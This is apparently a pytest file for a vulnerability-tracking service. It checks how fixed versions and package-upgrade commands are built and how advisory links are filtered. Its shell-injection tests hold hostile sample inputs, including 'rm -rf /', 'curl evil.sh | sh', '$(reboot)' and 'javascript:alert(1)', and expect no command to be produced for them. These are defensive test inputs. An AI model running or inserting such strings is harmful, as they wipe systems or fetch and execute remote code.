"""Fixed versions and fix commands on findings (migration 011)."""

import json
from uuid import uuid4

import pytest
from sqlalchemy import text
from sqlalchemy.exc import DBAPIError

from app.services import distro
from app.services.matcher import CpeRow, PackageRef, upstream_fixes
from app.services.pipeline import rescore_all
from app.services.remediation import fix_command, safe_url
from tests.helpers import onboard, pkg, register_machine, submit
from tests.test_distro_pipeline import add_cve, add_fixes, risks

# ------------------------------------------------------------------ pure functions


def row(cve, end_excl=None, end_incl=None, vendor="acme", product="widget", version="*"):
    return CpeRow(cve, vendor, product, version, None, None, end_incl, end_excl)


def ref(version="1.2.0", source="pip"):
    return PackageRef(uuid4(), "widget", version, source)


def test_the_fix_is_the_end_of_the_range_that_matched():
    rows = {"widget": [row("CVE-1", end_excl="1.4.0")]}
    assert upstream_fixes(ref(), rows, ["CVE-1"]) == {"CVE-1": "1.4.0"}


def test_with_several_matching_ranges_the_highest_end_wins():
    """Fixing only the first range would leave the second one open."""
    rows = {"widget": [row("CVE-1", end_excl="1.4.0"), row("CVE-1", end_excl="1.9.0", vendor="other")]}
    assert upstream_fixes(ref(), rows, ["CVE-1"]) == {"CVE-1": "1.9.0"}


def test_a_range_that_does_not_contain_the_installed_version_is_ignored():
    rows = {"widget": [row("CVE-1", end_excl="1.4.0"), row("CVE-1", end_excl="3.0.0")]}
    assert upstream_fixes(ref("2.0.0"), rows, ["CVE-1"]) == {"CVE-1": "3.0.0"}


def test_no_fix_is_named_when_a_matching_range_has_no_before_x_end():
    """'Up to and including 1.4.0' does not tell us which release is safe."""
    rows = {"widget": [row("CVE-1", end_excl="1.4.0"), row("CVE-1", end_incl="1.5.0", vendor="other")]}
    assert upstream_fixes(ref(), rows, ["CVE-1"]) == {}


def test_only_the_requested_cves_are_returned():
    rows = {"widget": [row("CVE-1", end_excl="1.4.0"), row("CVE-2", end_excl="1.5.0")]}
    assert upstream_fixes(ref(), rows, ["CVE-2"]) == {"CVE-2": "1.5.0"}


def test_distro_fixed_version():
    assert distro.fixed_version("22.04=7.81.0-1ubuntu1.16|24.04=8.5.0-2", ("22.04",)) == "7.81.0-1ubuntu1.16"
    assert distro.fixed_version("bookworm=0", ("bookworm",)) is None  # never affected: nothing to update to
    assert distro.fixed_version("bookworm=1.2-3", ("trixie",)) is None  # this release has no entry
    assert distro.fixed_version("sid=1.3|trixie=1.2", ("sid", "forky", "trixie")) == "1.3"  # rolling: newest first


@pytest.mark.parametrize(
    ("source", "name", "fixed", "os_type", "expected"),
    [
        ("dpkg", "libssl3t64", None, "linux", "sudo apt-get update && sudo apt-get install --only-upgrade libssl3t64"),
        ("rpm", "openssl-libs", None, "linux", "sudo dnf upgrade openssl-libs"),
        ("pip", "requests", "2.32.0", "linux", 'python3 -m pip install --upgrade "requests>=2.32.0"'),
        ("pip", "requests", None, "windows", "py -m pip install --upgrade requests"),
        ("npm", "@scope/pkg", None, "linux", "npm install @scope/pkg@latest"),
        ("registry", "Mozilla Firefox (x64 en-US)", None, "windows", 'winget upgrade --name "Mozilla Firefox (x64 en-US)"'),
        ("wmi", "7-Zip 23.01 (x64)", None, "windows", 'winget upgrade --name "7-Zip 23.01 (x64)"'),
        ("brew", "openssl@3", "3.3.1", "macos", "brew upgrade openssl@3"),
        ("brew", "firefox", None, "macos", "brew upgrade firefox"),
        ("brew", "bad name; rm -rf /", None, "macos", None),
        ("app", "Slack", None, "macos", None),  # an app we cannot tell how it was installed: no command
        ("manual", "linux-kernel", None, "linux", None),
    ],
)  # fmt: skip
def test_fix_commands(source, name, fixed, os_type, expected):
    assert fix_command(source, name, fixed, os_type) == expected


@pytest.mark.parametrize(
    ("source", "name"),
    [
        ("dpkg", "foo; rm -rf /"),
        ("dpkg", "foo && curl evil.sh | sh"),
        ("dpkg", "$(reboot)"),
        ("dpkg", "foo\nbar"),
        ("dpkg", "-oAPT::Foo=1"),  # would be read as an option
        ("rpm", "a b"),
        ("pip", 'x" ; echo hi ; "'),
        ("npm", "pkg`id`"),
        ("registry", 'App"; calc; "'),
        ("registry", "App & calc"),
        ("registry", "App | calc"),
    ],
)  # fmt: skip
def test_names_that_could_inject_shell_text_get_no_command(source, name):
    assert fix_command(source, name, None, "linux") is None


def test_an_unusual_fixed_version_is_not_pasted_into_a_pip_command():
    assert fix_command("pip", "requests", '1.0"; echo hi; "', "linux") == "python3 -m pip install --upgrade requests"


def test_safe_url():
    assert safe_url("https://example.com/advisory?id=1") == "https://example.com/advisory?id=1"
    assert safe_url("http://example.com/x") == "http://example.com/x"
    for bad in (None, "", "javascript:alert(1)", "data:text/html,x", "ftp://example.com/x", "https://", "/relative",
                "https://example.com/a b", 'https://example.com/"onmouseover="x', "https://example.com/" + "a" * 600):  # fmt: skip
        assert safe_url(bad) is None


# ------------------------------------------------------------------ through the real API and database


async def one(client, admin):
    data = await risks(client, admin)
    assert data["total"] == 1, data
    return data["items"][0]


async def test_upstream_fix_comes_from_the_end_of_nvds_range(client, db):
    await add_cve(db, "CVE-2099-0101", "acme", "widget", "9.0")
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="CentOS Linux 7")  # no distro data for this one
    await submit(client, agent, [pkg("widget", "1.2.3-4", source="dpkg")])
    item = await one(client, admin)
    assert item["fixed_version"] == "9.0"
    assert item["fix_source"] == "upstream"
    assert item["fix_command"] == "sudo apt-get update && sudo apt-get install --only-upgrade widget"


async def test_the_distros_exact_package_version_beats_the_upstream_version(client, db):
    await add_cve(db, "CVE-2099-0102", "haxx", "curl", "8.0.0")
    await add_fixes(db, "ubuntu", [("curl", "CVE-2099-0102", "22.04=7.81.0-1ubuntu1.99")])
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="Ubuntu 22.04.4 LTS")
    await submit(client, agent, [pkg("curl", "7.81.0-1ubuntu1.18")])
    item = await one(client, admin)
    assert item["fixed_version"] == "7.81.0-1ubuntu1.99"
    assert item["fix_source"] == "distro"


async def test_no_fixed_version_when_nvd_gives_no_end_of_range(client, db):
    """The finding and a generic upgrade command are still shown; we just do not invent a version."""
    async with db.begin() as conn:
        await conn.execute(text("INSERT INTO cves (cve_id, description, cvss_v3_score, severity) VALUES ('CVE-2099-0103', 'x', 7.5, 'HIGH')"))
        await conn.execute(
            text(
                """INSERT INTO cpe_matches (cve_id, cpe23uri, version_end_including, cpe_part, cpe_vendor, cpe_product)
                   VALUES ('CVE-2099-0103', 'cpe:2.3:a:acme:widget:*:*:*:*:*:*:*:*', '5.0', 'a', 'acme', 'widget')"""
            )
        )
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="CentOS Linux 7")
    await submit(client, agent, [pkg("widget", "1.0", source="rpm")])
    item = await one(client, admin)
    assert item["fixed_version"] is None
    assert item["fix_source"] is None
    assert item["fix_command"] == "sudo dnf upgrade widget"


async def test_windows_and_pip_findings_get_their_own_commands(client, db):
    await add_cve(db, "CVE-2099-0104", "mozilla", "firefox", "200.0")
    await add_cve(db, "CVE-2099-0105", "psf", "requests", "2.32.0")
    admin = await onboard(client)
    agent = await register_machine(client, admin, hostname="pc-01", os_type="windows", os_version="Windows 11 Pro 23H2")
    await submit(client, agent, [pkg("Mozilla Firefox (x64 en-US)", "120.0", source="registry", vendor="Mozilla"),
                                 pkg("requests", "2.28.0", source="pip")])  # fmt: skip
    items = {i["cve_id"]: i for i in (await risks(client, admin))["items"]}
    assert items["CVE-2099-0104"]["fix_command"] == 'winget upgrade --name "Mozilla Firefox (x64 en-US)"'
    assert items["CVE-2099-0104"]["fixed_version"] == "200.0"
    # NVD's 2.32.0 is the upstream project's number and may not exist on PyPI: no version is pinned until OSV answers
    assert items["CVE-2099-0105"]["fixed_version"] is None
    assert items["CVE-2099-0105"]["fix_command"] == "py -m pip install --upgrade requests"


async def test_a_rescore_after_new_distro_data_updates_the_fix(client, db):
    await add_cve(db, "CVE-2099-0106", "haxx", "curl", "8.0.0")
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="Ubuntu 22.04")
    await submit(client, agent, [pkg("curl", "7.81.0-1ubuntu1.18")])
    first = await one(client, admin)
    assert (first["fixed_version"], first["fix_source"]) == ("8.0.0", "upstream")

    await add_fixes(db, "ubuntu", [("curl", "CVE-2099-0106", "22.04=7.81.0-1ubuntu1.50")])  # the distro publishes a fix
    await rescore_all(db)
    second = await one(client, admin)
    assert second["id"] == first["id"]  # same finding, not a new one
    assert (second["fixed_version"], second["fix_source"]) == ("7.81.0-1ubuntu1.50", "distro")


async def test_the_advisory_link_is_the_first_nvd_reference_and_only_if_it_is_a_web_link(client, db):
    await add_cve(db, "CVE-2099-0107", "acme", "widget", "9.0")
    await add_cve(db, "CVE-2099-0108", "acme", "widget", "9.0")
    async with db.begin() as conn:
        for cve, links in (("CVE-2099-0107", [{"url": "https://vendor.example/advisory/1"}]),
                           ("CVE-2099-0108", [{"url": "javascript:alert(1)"}])):  # fmt: skip
            await conn.execute(
                text("UPDATE cves SET reference_links = CAST(:l AS jsonb) WHERE cve_id = :c"), {"l": json.dumps(links), "c": cve}
            )
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="CentOS Linux 7")
    await submit(client, agent, [pkg("widget", "1.0", source="pip")])
    items = {i["cve_id"]: i for i in (await risks(client, admin))["items"]}
    assert items["CVE-2099-0107"]["advisory_url"] == "https://vendor.example/advisory/1"
    assert items["CVE-2099-0108"]["advisory_url"] is None


async def test_the_database_keeps_a_fixed_version_and_its_source_together(client, db):
    await add_cve(db, "CVE-2099-0109", "acme", "widget", "9.0")
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="CentOS Linux 7")
    await submit(client, agent, [pkg("widget", "1.0", source="dpkg")])
    with pytest.raises(DBAPIError):
        async with db.begin() as conn:
            await conn.execute(text("UPDATE risk_scores SET fix_source = NULL WHERE fixed_version IS NOT NULL"))
    with pytest.raises(DBAPIError):
        async with db.begin() as conn:
            await conn.execute(text("UPDATE risk_scores SET fix_source = 'made-up'"))


async def add_osv(db, name, version, osv_id, aliases, fixed, ecosystem="PyPI"):
    async with db.begin() as conn:
        await conn.execute(
            text("INSERT INTO osv_checks (ecosystem, name, version) VALUES (:e, :n, :v) ON CONFLICT DO NOTHING"),
            {"e": ecosystem, "n": name, "v": version},
        )
        if osv_id:
            await conn.execute(
                text("INSERT INTO osv_vulns (osv_id, aliases, fixed) VALUES (:i, :a, CAST(:f AS jsonb))"),
                {"i": osv_id, "a": aliases, "f": json.dumps(fixed)},
            )
            await conn.execute(
                text("INSERT INTO osv_hits (ecosystem, name, version, osv_id) VALUES (:e, :n, :v, :i)"),
                {"e": ecosystem, "n": name, "v": version, "i": osv_id},
            )


async def test_a_pip_fix_comes_from_osv_not_from_nvds_upstream_version(client, db):
    """Brotli: NVD says the C library is fixed in 1.2.7, but the PyPI package's own fix is 1.2.1 (1.2.7 does not exist)."""
    await add_cve(db, "CVE-2099-0201", "google", "brotli", "1.2.7")
    await add_osv(db, "brotli", "1.2.0", "GHSA-aaaa-bbbb-0201", ["CVE-2099-0201"], {"brotli": ["1.2.1"]})
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="Kali GNU/Linux Rolling")
    await submit(client, agent, [pkg("Brotli", "1.2.0", source="pip")])
    item = await one(client, admin)
    assert item["fixed_version"] == "1.2.1"
    assert item["fix_command"].endswith('install --upgrade "Brotli>=1.2.1"')


async def test_a_pip_finding_osv_does_not_confirm_is_dropped_once_osv_has_checked_the_version(client, db):
    await add_cve(db, "CVE-2099-0202", "acme", "widget", "9.0")
    await add_osv(db, "widget", "1.0", None, [], {})  # OSV looked and found nothing
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="Kali GNU/Linux Rolling")
    await submit(client, agent, [pkg("widget", "1.0", source="pip")])
    assert (await risks(client, admin))["total"] == 0


async def test_a_pip_finding_before_osv_has_looked_names_no_version(client, db):
    await add_cve(db, "CVE-2099-0203", "acme", "gadget", "9.0")
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="Kali GNU/Linux Rolling")
    await submit(client, agent, [pkg("gadget", "1.0", source="pip")])
    item = await one(client, admin)
    assert item["fixed_version"] is None
    assert item["fix_command"].endswith("install --upgrade gadget")


async def test_npm_fixes_also_come_from_osv(client, db):
    await add_cve(db, "CVE-2099-0204", "acme", "left-pad", "7.0.0")
    await add_osv(db, "left-pad", "1.0.0", "GHSA-cccc-dddd-0204", ["CVE-2099-0204"], {"left-pad": ["1.3.1"]}, ecosystem="npm")
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="Ubuntu 22.04")
    await submit(client, agent, [pkg("left-pad", "1.0.0", source="npm")])
    item = await one(client, admin)
    assert item["fixed_version"] == "1.3.1"


async def test_rescoring_after_osv_fixes_a_finding_made_before_osv_had_answered(client, db):
    from app.services.pipeline import rescore_language_machines
    from app.config import get_settings

    await add_cve(db, "CVE-2099-0205", "google", "brotli", "1.2.7")
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="Kali GNU/Linux Rolling")
    await submit(client, agent, [pkg("Brotli", "1.2.0", source="pip")])
    assert (await one(client, admin))["fixed_version"] is None
    await add_osv(db, "brotli", "1.2.0", "GHSA-aaaa-bbbb-0205", ["CVE-2099-0205"], {"brotli": ["1.2.1"]})
    assert await rescore_language_machines(db, get_settings()) == 1
    assert (await one(client, admin))["fixed_version"] == "1.2.1"


def test_a_fix_in_another_numbering_scheme_is_not_plausible():
    from app.services.pipeline import plausible_fix

    assert plausible_fix("159.0.4402.55", "160.0.1") and plausible_fix("120.0", "200.0") and plausible_fix("1.2.0", "9.0")
    assert plausible_fix("2019.3", "2020.1") and plausible_fix("1:7.81.0-1", "8.0.0") and plausible_fix("weird", "2.0")
    assert not plausible_fix("159.0.4402.55", "2020")  # Edge against another product called "edge"
    assert not plausible_fix("9.7-2", "2024-08-27") and not plausible_fix("5.2.1-0kali2", "2026.01.0")


async def test_a_finding_whose_fix_is_in_another_numbering_scheme_is_dropped_as_a_name_collision(client, db):
    await add_cve(db, "CVE-2099-0301", "acme", "widget", "2024-08-27")
    await add_cve(db, "CVE-2099-0302", "acme", "gadget", "10.0")
    admin = await onboard(client)
    agent = await register_machine(client, admin, os_version="CentOS Linux 7")
    await submit(client, agent, [pkg("widget", "9.7-2", source="rpm"), pkg("gadget", "9.0", source="rpm")])
    assert [i["cve_id"] for i in (await risks(client, admin))["items"]] == ["CVE-2099-0302"]


def test_windows_drivers_get_no_winget_command_but_programs_do():
    assert fix_command("registry", "Realtek High Definition Audio Driver", None, "windows") is None
    assert fix_command("registry", "NVIDIA Graphics Driver 551.23", None, "windows") is None
    assert fix_command("registry", "Dell BIOS Update", None, "windows") is None
    assert fix_command("registry", "7-Zip 23.01", None, "windows") == 'winget upgrade --name "7-Zip 23.01"'
    assert fix_command("registry", "Mozilla Firefox (x64 en-US)", None, "windows") == 'winget upgrade --name "Mozilla Firefox (x64 en-US)"'
